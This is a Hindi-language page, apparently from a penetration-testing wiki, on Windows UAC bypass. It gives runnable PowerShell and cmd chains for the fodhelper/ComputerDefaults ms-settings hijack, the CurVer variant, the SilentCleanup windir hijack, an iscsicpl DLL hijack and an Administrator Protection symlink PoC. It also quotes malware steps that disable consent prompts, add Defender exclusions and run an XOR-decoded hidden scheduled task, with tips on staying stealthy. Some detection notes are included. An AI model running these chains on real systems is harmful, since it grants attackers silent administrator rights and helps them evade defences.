विश्वसनीय बाइनरी `fodhelper.exe` आधुनिक Windows में स्वतः उन्नत विशेषाधिकारों के साथ चलती है। लॉन्च होने पर, यह नीचे दिए गए प्रति-उपयोगकर्ता रजिस्ट्री पथ को `DelegateExecute` क्रिया की पुष्टि किए बिना क्वेरी करती है। वहाँ कोई कमांड रखने से मध्यम अखंडता वाली प्रक्रिया (जिसका उपयोगकर्ता Administrators समूह का सदस्य हो) UAC प्रॉम्प्ट के बिना उच्च अखंडता वाली प्रक्रिया शुरू कर सकती है।

fodhelper द्वारा क्वेरी किया गया रजिस्ट्री पथ:
```text
HKCU\Software\Classes\ms-settings\Shell\Open\command
```

<details>
<summary>PowerShell चरण (अपना पेलोड सेट करें, फिर ट्रिगर करें)</summary>

```powershell
# Optional: from a 32-bit shell on 64-bit Windows, spawn a 64-bit PowerShell for stability
C:\\Windows\\sysnative\\WindowsPowerShell\\v1.0\\powershell -nop -w hidden -c "$PSVersionTable.PSEdition"

# 1) Create the vulnerable key and values
New-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force | Out-Null

# 2) Set default command to your payload (example: reverse shell or cmd)
# Replace <BASE64_PS> with your base64-encoded PowerShell (or any command)
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "powershell -ExecutionPolicy Bypass -WindowStyle Hidden -e <BASE64_PS>" -Force

# 3) Trigger auto-elevation
Start-Process -FilePath "C:\\Windows\\System32\\fodhelper.exe"

# 4) (Recommended) Cleanup
Remove-Item -Path "HKCU:\Software\Classes\ms-settings\Shell\Open" -Recurse -Force
```

</details>
Notes:
- यह तब काम करता है जब वर्तमान उपयोगकर्ता Administrators समूह का सदस्य हो और UAC स्तर डिफ़ॉल्ट/उदार हो (अतिरिक्त प्रतिबंधों वाले Always Notify पर नहीं)।
- 64-बिट Windows पर 32-बिट प्रक्रिया से 64-बिट PowerShell शुरू करने के लिए `sysnative` पथ का उपयोग करें।
- पेलोड कोई भी कमांड हो सकता है (PowerShell, cmd या EXE पथ)। गुप्त रूप से काम करने के लिए प्रॉम्प्ट दिखाने वाले UI से बचें।

#### <span class="translation-source-anchor" id="computerdefaultsexe-trigger-for-the-same-ms-settings-handler"></span>उसी `ms-settings` हैंडलर के लिए `ComputerDefaults.exe` ट्रिगर

`ComputerDefaults.exe`, `fodhelper.exe` की तरह ही प्रति-उपयोगकर्ता `ms-settings\Shell\Open\command` संबद्धता को हल करता है।<sup>[[13]](#references)[[14]](#references)</sup> ऊपर डिफ़ॉल्ट कमांड और खाली `DelegateExecute` मान सेट करने के बाद, वैकल्पिक ट्रिगर के रूप में `Start-Process "$env:WINDIR\System32\ComputerDefaults.exe"` का उपयोग करें; रजिस्ट्री सेटअप दोबारा न करें।<sup>[[13]](#references)[[14]](#references)</sup> ऊपर दिए गए `fodhelper.exe` नोट्स में बताई गई मध्यम-अखंडता वाले व्यवस्थापक और UAC नीति की पूर्वापेक्षाएँ यहाँ भी लागू होती हैं।<sup>[[2]](#references)[[3]](#references)</sup> UACME इस ट्रिगर को Windows 10 RS4 (बिल्ड 17134) से सूचीबद्ध करता है, इसलिए लक्षित बिल्ड पर इसकी पुष्टि करें।<sup>[[3]](#references)</sup>

#### <span class="translation-source-anchor" id="curverextension-hijack-variant-hkcu-only"></span>CurVer/एक्सटेंशन हाइजैक का रूपांतर (केवल HKCU)

`fodhelper.exe` का दुरुपयोग करने वाले हाल के नमूने `DelegateExecute` से बचते हैं और इसके बजाय प्रति-उपयोगकर्ता `CurVer` मान के ज़रिए **`ms-settings` ProgID को रीडायरेक्ट** करते हैं। स्वतः उन्नत विशेषाधिकारों के साथ चलने वाली बाइनरी अब भी `HKCU` के अंतर्गत हैंडलर खोजती है, इसलिए कुंजियाँ रखने के लिए व्यवस्थापक टोकन की आवश्यकता नहीं होती:<sup>[[5]](#references)</sup>

```powershell
# Point ms-settings to a custom extension (.thm) and map that extension to our payload
New-Item -Path "HKCU:\Software\Classes\.thm\Shell\Open" -Force | Out-Null
New-ItemProperty -Path "HKCU:\Software\Classes\.thm\Shell\Open\command" -Name "(default)" -Value "C:\\ProgramData\\rKXujm.exe" -Force | Out-Null
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings" -Name "CurVer" -Value ".thm" -Force

Start-Process "C:\\Windows\\System32\\fodhelper.exe"   # auto-elevates and runs rKXujm.exe
```

उन्नत विशेषाधिकार मिलने के बाद, मैलवेयर अक्सर **आगे के प्रॉम्प्ट बंद** करने के लिए `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\ConsentPromptBehaviorAdmin` को `0` पर सेट करता है, फिर बचाव से बचने के अन्य उपाय करता है (उदाहरण के लिए, `Add-MpPreference -ExclusionPath C:\ProgramData`) और उच्च अखंडता के साथ चलने के लिए पर्सिस्टेंस फिर से बनाता है। एक सामान्य पर्सिस्टेंस टास्क, डिस्क पर **XOR-एन्क्रिप्टेड PowerShell स्क्रिप्ट** रखता है और हर घंटे उसे डिकोड करके मेमोरी में निष्पादित करता है:<sup>[[5]](#references)</sup>

```powershell
schtasks /create /sc hourly /tn "OneDrive Startup Task" /rl highest /tr "cmd /c powershell -w hidden $d=[IO.File]::ReadAllBytes('C:\ProgramData\VljE\zVJs.ps1');$k=[Text.Encoding]::UTF8.GetBytes('Q');for($i=0;$i -lt $d.Length;$i++){$d[$i]=$d[$i]-bxor$k[$i%$k.Length]};iex ([Text.Encoding]::UTF8.GetString($d))"
```

यह रूपांतर ड्रॉपर को साफ़ करके केवल चरणबद्ध पेलोड छोड़ता है, इसलिए इसका पता लगाने के लिए **`CurVer` हाइजैक**, `ConsentPromptBehaviorAdmin` में छेड़छाड़, Defender अपवाद जोड़ने, या PowerShell को मेमोरी में डिकोड करने वाले शेड्यूल्ड टास्क की निगरानी पर निर्भर रहना पड़ता है।<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="uac-bypass-via-silentcleanup-task-hkcuenvironmentwindir"></span>`SilentCleanup` टास्क के ज़रिए UAC बायपास (`HKCU\Environment\windir`)

`SilentCleanup`, `cleanmgr.exe` को उच्चतम विशेषाधिकारों के साथ शुरू करता है और उपयोगकर्ता के एनवायरनमेंट से `%windir%` का विस्तार करता है। यदि आपका नियंत्रण `HKCU\Environment\windir` पर है, तो आप इस विस्तार को किसी भी कमांड पर रीडायरेक्ट करके सहमति डायलॉग के बिना उच्च अखंडता प्राप्त कर सकते हैं।<sup>[[8]](#references)</sup> हाल के बिल्ड पर भी यह तरीका आज़माना उचित है, क्योंकि UACME इस तकनीक को सक्रिय सूची में रखता है और हाल के इश्यू ट्रैकिंग से पता चलता है कि Windows 11 24H2 में शायद केवल उद्धरण-चिह्नों में मामूली बदलाव की ज़रूरत हो।<sup>[[3]](#references)</sup>

```cmd
reg add "HKCU\Environment" /v windir /d "cmd.exe /c start powershell.exe" /f
schtasks /Run /TN "\Microsoft\Windows\DiskCleanup\SilentCleanup"
reg delete "HKCU\Environment" /v windir /f
```

यदि उस बिल्ड पर टास्क पथ के चारों ओर उद्धरण-चिह्न लगाता है, तो पेलोड के अंत में उद्धरण-चिह्न जोड़कर फिर से प्रयास करें (उदाहरण के लिए `cmd.exe"`)। परीक्षण के बाद हमेशा `HKCU\Environment\windir` साफ़ करें।

#### <span class="translation-source-anchor" id="more-uac-bypass"></span>UAC बायपास के अन्य तरीके

UI फ़्लो, COM ऑब्जेक्ट या डेस्कटॉप इंटरैक्शन का दुरुपयोग करने वाले कई क्लासिक UAC बायपास के लिए पीड़ित के साथ **पूरा इंटरैक्टिव सेशन** आवश्यक होता है; सामान्य `nc.exe` शेल या **Session 0** में चलने वाली सेवा अक्सर पर्याप्त नहीं होती।

अक्सर **meterpreter** सेशन का उपयोग करके आप यह समस्या हल कर सकते हैं। ऐसे **प्रोसेस** पर माइग्रेट करें जिसका **Session** मान **1** हो:

![ms-settings को किसी कस्टम एक्सटेंशन (.thm) की ओर इंगित करें और उस एक्सटेंशन को हमारे पेलोड से मैप करें - UAC बायपास के और तरीके: आप इसे मीटरप्रेटर सेशन का उपयोग करके प्राप्त कर सकते हैं। ऐसे प्रोसेस पर माइग्रेट करें जिसमें सेशन...](<../../images/image (863).png>)

(_explorer.exe_ काम करना चाहिए)

### <span class="translation-source-anchor" id="uac-bypass-with-gui"></span>GUI के साथ UAC बायपास

अगर आपके पास **GUI तक पहुँच है, तो UAC प्रॉम्प्ट आने पर आप उसे स्वीकार कर सकते हैं** ; आपको वास्तव में किसी तकनीकी बायपास की ज़रूरत नहीं है। इसलिए, UAC द्वारा पैदा की गई व्यावहारिक बाधा को पार करने के लिए अक्सर GUI सेशन प्राप्त करना ही काफ़ी होता है।

इसके अलावा, अगर आपको किसी ऐसे व्यक्ति का GUI सेशन मिल जाए जिसका वह उपयोग कर रहा था (संभवतः RDP के ज़रिए), तो उसमें **कुछ टूल एडमिनिस्ट्रेटर के रूप में चल रहे होंगे** , जिनसे आप सीधे **चला** सकते हैं, उदाहरण के लिए, **cmd** को **एडमिन के रूप में** बिना UAC से दोबारा प्रॉम्प्ट आए, जैसे [**https://github.com/oski02/UAC-GUI-Bypass-appverif**](https://github.com/oski02/UAC-GUI-Bypass-appverif)। यह थोड़ा ज़्यादा **गुप्त** हो सकता है।

### <span class="translation-source-anchor" id="noisy-brute-force-uac-bypass"></span>शोर मचाने वाला ब्रूट-फ़ोर्स UAC बायपास

अगर शोर स्वीकार्य है, तो [**ForceAdmin**](https://github.com/Chainski/ForceAdmin) जैसा टूल बार-बार एलिवेशन का अनुरोध कर सकता है, जब तक उपयोगकर्ता उसे स्वीकार न कर ले।

### <span class="translation-source-anchor" id="your-own-bypass---basic-uac-bypass-methodology"></span>अपना बायपास - बुनियादी UAC बायपास पद्धति

**UACME** पर नज़र डालने से आपको पता चलेगा कि **कई UAC बायपास DLL हाइजैकिंग का दुरुपयोग करते हैं** (अक्सर एलिवेटेड बाइनरी से लिखने योग्य पाथ में मौजूद हमलावर-नियंत्रित DLL लोड करवाकर)। [DLL हाइजैकिंग की भेद्यता ढूँढ़ने का तरीका जानने के लिए यह पढ़ें](../windows-local-privilege-escalation/dll-hijacking/index.html)।

1. ऐसी बाइनरी ढूँढ़ें जो **अपने आप एलिवेट हो** (जाँचें कि चलाने पर वह उच्च इंटेग्रिटी स्तर में चलती है)।
2. procmon से ऐसे "**NAME NOT FOUND**" इवेंट ढूँढ़ें जिनका **DLL हाइजैकिंग** के लिए दुरुपयोग किया जा सकता है।
3. संभवतः आपको DLL को कुछ **सुरक्षित पाथ** (जैसे C:\Windows\System32) के अंदर **लिखना** होगा, जहाँ आपके पास लिखने की अनुमति नहीं है। आप इससे बचने के लिए यह इस्तेमाल कर सकते हैं:
   1. **wusa.exe**: Windows 7, 8 और 8.1। यह CAB फ़ाइल की सामग्री को सुरक्षित पाथ में निकालने देता है (क्योंकि यह टूल उच्च इंटेग्रिटी स्तर से चलाया जाता है)।
   2. **IFileOperation**: Windows 10।
4. सुरक्षित पाथ में अपना DLL कॉपी करने और कमज़ोर तथा अपने आप एलिवेट होने वाली बाइनरी चलाने के लिए एक **स्क्रिप्ट** तैयार करें।

### <span class="translation-source-anchor" id="another-uac-bypass-technique"></span>UAC बायपास की एक अन्य तकनीक

इसमें यह देखना शामिल है कि क्या कोई **अपने आप एलिवेट होने वाली बाइनरी** **रजिस्ट्री** से किसी **बाइनरी** या **कमांड** का **नाम/पाथ** **पढ़ने** की कोशिश करती है, जिसे **निष्पादित** किया जाना है (यह ज़्यादा दिलचस्प है अगर बाइनरी यह जानकारी **HKCU** के अंदर खोजती है)।

### <span class="translation-source-anchor" id="uac-bypass-via-syswow64iscsicplexe--user-path-dll-hijack"></span>`SysWOW64\iscsicpl.exe` + उपयोगकर्ता `PATH` DLL हाइजैक के ज़रिए UAC बायपास

32-बिट `C:\Windows\SysWOW64\iscsicpl.exe` एक **अपने आप एलिवेट होने वाली** बाइनरी है, जिसका उपयोग सर्च ऑर्डर के ज़रिए `iscsiexe.dll` लोड करने के लिए किया जा सकता है। यदि आप किसी **उपयोगकर्ता द्वारा लिखे जा सकने वाले** फ़ोल्डर में दुर्भावनापूर्ण `iscsiexe.dll` रख सकें और फिर मौजूदा उपयोगकर्ता का `PATH` बदल दें (उदाहरण के लिए, `HKCU\Environment\Path` के ज़रिए), ताकि उस फ़ोल्डर को खोजा जाए, तो Windows एलिवेटेड `iscsicpl.exe` प्रोसेस के अंदर हमलावर का DLL **UAC प्रॉम्प्ट दिखाए बिना** लोड कर सकता है।<sup>[[1]](#references)[[6]](#references)</sup>

व्यावहारिक सुझाव:
- यह तब उपयोगी होता है जब वर्तमान उपयोगकर्ता **Administrators** समूह में हो, लेकिन UAC के कारण **Medium Integrity** पर चल रहा हो।
- इस बायपास के लिए **SysWOW64** वाली कॉपी प्रासंगिक है। **System32** वाली कॉपी को अलग बाइनरी मानें और उसके व्यवहार की स्वतंत्र रूप से पुष्टि करें।
- यह तकनीक **ऑटो-एलिवेशन** और **DLL खोज-क्रम हाइजैकिंग** का संयोजन है, इसलिए अन्य UAC बायपास के लिए इस्तेमाल किया जाने वाला वही ProcMon वर्कफ़्लो, अनुपस्थित DLL लोड की पुष्टि करने में उपयोगी है।

न्यूनतम प्रवाह:

```cmd
copy iscsiexe.dll %TEMP%\iscsiexe.dll
reg add "HKCU\Environment" /v Path /t REG_SZ /d "%TEMP%" /f
C:\Windows\System32\cmd.exe /c C:\Windows\SysWOW64\iscsicpl.exe
```

पहचान के तरीके:
- `reg add` / `HKCU\Environment\Path` में रजिस्ट्री लेखन के तुरंत बाद `C:\Windows\SysWOW64\iscsicpl.exe` चलाए जाने पर अलर्ट करें।
- **उपयोगकर्ता-नियंत्रित** स्थानों, जैसे `%TEMP%` या `%LOCALAPPDATA%\Microsoft\WindowsApps`, में `iscsiexe.dll` की तलाश करें।
- `iscsicpl.exe` के लॉन्च का संबंध असामान्य चाइल्ड प्रोसेस या सामान्य Windows डायरेक्टरी से बाहर से लोड किए गए DLL से जोड़ें।

### <span class="translation-source-anchor" id="newer-research-worth-checking-separately"></span>नए शोध, जिन्हें अलग से देखना उपयोगी होगा

2024 के बाद की कुछ चेन अब क्लासिक `HKCU\Software\Classes` रजिस्ट्री हाइजैक जैसी नहीं दिखतीं। उदाहरण के लिए, एक्टिवेशन-कॉन्टेक्स्ट कैश को दूषित करके **ड्राइव का पुनः मानचित्रण** और **DLL पुनर्निर्देशन** की कड़ी बनाई जा सकती है, जिससे `ctfmon.exe` जैसे भरोसेमंद UI / स्वतः-उन्नत बाइनरी और `fodhelper.exe` जैसे बाद के लक्ष्यों के ज़रिए मध्यम से उच्च इंटेग्रिटी तक पहुँचा जा सकता है। यहाँ बड़ा PoC दोहराने के बजाय, संक्षिप्त पेलोड उदाहरण यहाँ देखें:

{{#ref}}
../windows-local-privilege-escalation/windows-c-payloads.md
{{#endref}}

### <span class="translation-source-anchor" id="administrator-protection-preview-drive-letter-hijack-via-per-logon-session-dos-device-map"></span>Administrator Protection (पूर्वावलोकन): प्रति-लॉगऑन-सत्र DOS डिवाइस मैप के ज़रिए ड्राइव-अक्षर हाइजैक

> [!NOTE]
> अगस्त 2026 तक, Microsoft अब भी Administrator Protection को **Insider पूर्वावलोकन** के रूप में दस्तावेज़ित करता है: अक्टूबर 2025 का रोलआउट वापस ले लिया गया था और इसे बाद की तारीख़ में जारी करने की योजना है। इन चेन का परीक्षण करने से पहले पुष्टि करें कि **Admin Approval Mode with Administrator protection** वास्तव में सक्षम है और डिवाइस रीबूट किया गया है; केवल स्टॉक 25H2 संस्करण-स्ट्रिंग से यह साबित नहीं होता कि सुविधा सक्रिय है।<sup>[[10]](#references)</sup>

Windows 11 25H2 के पूर्वावलोकन बिल्ड पर `RAiLaunchAdminProcess` / UIAccess के संपूर्ण हमले-क्षेत्र के लिए, समर्पित पृष्ठ देखें:

{{#ref}}
../windows-local-privilege-escalation/uiaccess-admin-protection-bypass.md
{{#endref}}

Windows 11 25H2 “Administrator Protection” प्रति-सत्र `\Sessions\0\DosDevices/<LUID>` मैप के साथ shadow-admin टोकन इस्तेमाल करता है। पहले `\??` रिज़ॉल्यूशन पर `SeGetTokenDeviceMap` इसे देर से बनाता है। यदि हमलावर shadow-admin टोकन का प्रतिरूपण केवल **SecurityIdentification** स्तर पर करता है, तो डायरेक्टरी का **स्वामी** हमलावर बनता है (`CREATOR OWNER` से विरासत में), जिससे ऐसे ड्राइव-अक्षर लिंक बनाए जा सकते हैं जिन्हें `\GLOBAL??` पर प्राथमिकता मिलती है।<sup>[[7]](#references)</sup>

**चरण:**

1. कम-विशेषाधिकार वाले सत्र से, बिना प्रॉम्प्ट वाला shadow-admin `runonce.exe` शुरू करने के लिए `RAiProcessRunOnce` कॉल करें।
2. उसके प्राथमिक टोकन को **पहचान** टोकन में डुप्लिकेट करें और हमलावर के स्वामित्व में `\Sessions\0\DosDevices/<LUID>` बनवाने के लिए `\??` खोलते समय उसका प्रतिरूपण करें।
3. वहाँ `C:` का एक सिमलिंक बनाकर उसे हमलावर-नियंत्रित स्टोरेज की ओर इंगित करें; उस सत्र में इसके बाद की फ़ाइल-सिस्टम पहुँचों में `C:` हमलावर के पथ पर रिज़ॉल्व होगा, जिससे बिना प्रॉम्प्ट DLL/फ़ाइल हाइजैक करना संभव होगा।

**PowerShell PoC (NtObjectManager):**
```powershell
$pid = Invoke-RAiProcessRunOnce
$p = Get-Process -Id $pid
$t = Get-NtToken -Process $p
$id = New-NtTokenDuplicate -Token $t -ImpersonationLevel Identification
Invoke-NtToken $id -ImpersonationLevel Identification { Get-NtDirectory "\??" | Out-Null }
$auth = Get-NtTokenId -Authentication -Token $id
New-NtSymbolicLink "\Sessions\0\DosDevices/$auth/C:" "\??\\C:\\Users\\attacker\\loot"
```

प्रीव्यू होस्ट पर, Administrator Protection अनुमोदनों और विफलताओं को `Microsoft-Windows-LUA` प्रदाता के अंतर्गत ETW इवेंट **15031** और **15032** के रूप में दर्ज करता है। इन इवेंट में अनुरोधकर्ता SID, एप्लिकेशन पथ, परिणाम, प्रबंधित प्रशासक खाता और प्रमाणीकरण विधि शामिल होती है, इसलिए बार-बार किए गए एक्सप्लॉइट प्रयास या UI को चलाने की विफल कोशिशें टेलीमेट्री से बची नहीं रहतीं।<sup>[[10]](#references)</sup>

```cmd
logman start AdminProtectionTrace -p {93c05d69-51a3-485e-877f-1806a8731346} -ets
rem reproduce the elevation attempt
logman stop AdminProtectionTrace -ets
```



### <span class="translation-source-anchor" id="secure-desktop-input-forwarded-through-a-writable-shared-memory-ring"></span>लिखने योग्य साझा-मेमोरी रिंग के ज़रिए सुरक्षित डेस्कटॉप इनपुट अग्रेषित करना

यदि मध्यम-अखंडता वाला उपयोगकर्ता उसके इनपुट IPC में लिख सकता है, तो सुरक्षित-डेस्कटॉप हेल्पर UAC प्रॉम्प्ट को कमज़ोर कर सकता है। रिपोर्ट किए गए Steam डिज़ाइन में, `IClientSecureDesktop::BStartStreaming` `secure_desktop_capture.exe` को `winsta0\winlogon` पर SYSTEM के रूप में शुरू करता है। यह उपयोगकर्ता को `GENERIC_ALL` एक्सेस के साथ `Global\SecureDesktopInput_mem-IPCWrapper` उपलब्ध कराता है; हेल्पर रिंग एंट्रीज़ का उपयोग करता है और सुरक्षित डेस्कटॉप पर `SendInput` कॉल करता है। यह UIAccess या `PromptOnSecureDesktop` को बदलने से अलग है: इनपुट उस प्रक्रिया द्वारा अग्रेषित किया जाता है जो पहले से वहाँ चल रही होती है। क्लाइंट इस हैंडलर तक कैसे पहुँचता है, इसके लिए [सेवा IPC बूटस्ट्रैप](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#shared-memory-bootstrap-into-privileged-service-ipc) देखें। <sup>[[15]](#references)[[16]](#references)</sup>

रिंग में 173 बाइट के 128 स्लॉट हैं। इसके राइट और रीड काउंटर `0x414` और `0x418` पर हैं, जबकि स्लॉट `N` `0x41c + 173*N` पर है। प्लेनटेक्स्ट के लिए स्लॉट का पहला बाइट `0` पर सेट करें, उसके तुरंत बाद 40-बाइट Windows `INPUT` कॉपी करें, फिर राइट काउंटर आगे बढ़ाएँ। सहमति प्रॉम्प्ट देख रहे मध्यम-अखंडता वाले प्रशासक के लिए, एलिवेशन का अनुरोध करने वाला एक्ज़ीक्यूटेबल लॉन्च करने के बाद कीबोर्ड पर `Y` की-डाउन/की-अप से UAC का सकारात्मक विकल्प सक्रिय हो सकता है; यह मानक-उपयोगकर्ता क्रेडेंशियल प्रॉम्प्ट का उत्तर नहीं दे सकता। **सहमति की शर्त अब भी महत्वपूर्ण है**: हेल्पर इनपुट तभी अग्रेषित करता है, जब उपयोगकर्ता ने मौजूदा 90-दिवसीय प्राधिकरण अवधि के लिए उसके `InputEnabled` प्रॉम्प्ट को अनुमोदित किया हो। केवल पढ़ने/लिखने योग्य मैपिंग से यह साबित नहीं होता कि इनपुट प्रॉम्प्ट तक पहुँचता है; नियंत्रित परीक्षण से पहले और बाद के रीड काउंटर की तुलना करें। <sup>[[15]](#references)[[16]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [LOLBAS: Iscsicpl.exe](https://lolbas-project.github.io/lolbas/Binaries/Iscsicpl/)
- [2] [Microsoft Docs – उपयोगकर्ता खाता नियंत्रण कैसे काम करता है](https://learn.microsoft.com/windows/security/identity-protection/user-account-control/how-user-account-control-works)
- [3] [UACME – UAC बायपास तकनीकों का संग्रह](https://github.com/hfiref0x/UACME)
- [4] [WinPwnage – UAC बायपास संगतता स्कैनर और लॉन्चर](https://github.com/rootm0s/WinPwnage)
- [5] [Checkpoint Research – KONNI ने PowerShell बैकडोर बनाने के लिए AI अपनाया](https://research.checkpoint.com/2026/konni-targets-developers-with-ai-malware/)
- [6] [Check Point Research – Operation TrueChaos: दक्षिण-पूर्व एशियाई सरकारी लक्ष्यों के विरुद्ध 0-Day एक्सप्लॉइटेशन](https://research.checkpoint.com/2026/operation-truechaos-0-day-exploitation-against-southeast-asian-government-targets/)
- [7] [Project Zero – Windows Administrator Protection को बायपास करना](https://projectzero.google/2026/26/windows-administrator-protection.html)
- [8] [Sigma / Detection.FYI – SilentCleanup टास्क का उपयोग करके UAC बायपास](https://detection.fyi/sigmahq/sigma/windows/registry/registry_set/registry_set_bypass_uac_using_silentcleanup_task/)
- [9] [R41N3RZUF477 – UnifiedConsent, TabTip और Narrator के Always Notify बायपास](https://github.com/hfiref0x/UACME/issues/173)
- [10] [Microsoft Learn – प्रशासक सुरक्षा](https://learn.microsoft.com/en-us/windows/security/application-security/application-control/administrator-protection/)
- [11] [Google Project Zero – .NET से स्थानीय Windows RPC सर्वर को कॉल करना](https://projectzero.google/2019/12/calling-local-windows-rpc-servers-from.html)
- [12] [Kaspersky Securelist – HoneyMyte ने हस्ताक्षरित Windows कर्नेल रूटकिट के साथ CoolClient को बेहतर बनाया](https://securelist.com/honeymyte-coolclient-driver-rootkit/121028)
- [13] [Group-IB – KGB RAT: जासूसी करने, चोरी करने और आतंक फैलाने के लिए बनाया गया पूरी तरह से अदृश्य Windows ट्रोजन](https://www.group-ib.com/blog/kgb-rat-windows-fud-trojan/)
- [14] [LOLBAS – ComputerDefaults.exe](https://lolbas-project.github.io/lolbas/Binaries/ComputerDefaults/)
- [15] [Atredis – वाल्व को चालू करना](https://atredis.com/blog/2026/10/28/turning-the-valve)
- [16] [Atredis – वाल्व को चालू करने के PoC](https://github.com/atredispartners/proof-of-concept/tree/main/turning-the-valve/code)
- [17] [QuickAssist UAC बायपास मूल PoC](https://github.com/R41N3RZUF477/QuickAssist_UAC_Bypass)
- [18] [Microsoft Edge WebView2 BrowserExecutableFolder नीति](https://learn.microsoft.com/en-us/deployedge/microsoft-edge-webview-policies)
- [19] [Project Zero – UI Access का दुरुपयोग करके Administrator Protection को बायपास करना](https://projectzero.google/2026/02/windows-administrator-protection.html)
{{#include ../../banners/hacktricks-training.md}}
